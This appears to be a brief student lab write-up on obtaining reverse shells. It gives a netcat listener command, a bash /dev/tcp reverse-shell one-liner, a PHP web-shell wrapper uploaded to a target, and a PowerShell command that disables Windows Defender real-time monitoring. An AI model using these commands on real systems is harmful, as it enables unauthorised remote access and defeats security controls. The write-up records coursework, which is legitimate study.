For this lab I had some intial and later on authentication errors come up, I was able to get past the first one and will try to see if there is anything I can do for the future ones. 

The first part of this lab I used the nc -nlvp 4449 command for the netcat listener

Afterward, I used the command /bin/bash -i >& /dev/tcp/10.0.17.150/4449 0>&1 once I was ssh'ed into the box


Afterward, I created a simple PHP script to run that command via 

<?PHP


'$output1 = exec("/bin/bash -i >& /dev/tcp/10.0.99.110/4449 0>&1")'



Once I was there I uploaded the script and I nativaged to the netcat listen URL and was connected to the box


Afterward we had to run a large command which I had some issues with starting with that I had to disable windows defender over powershell via 


Set-MpPreference -DisableRealTimeMonitoring $true

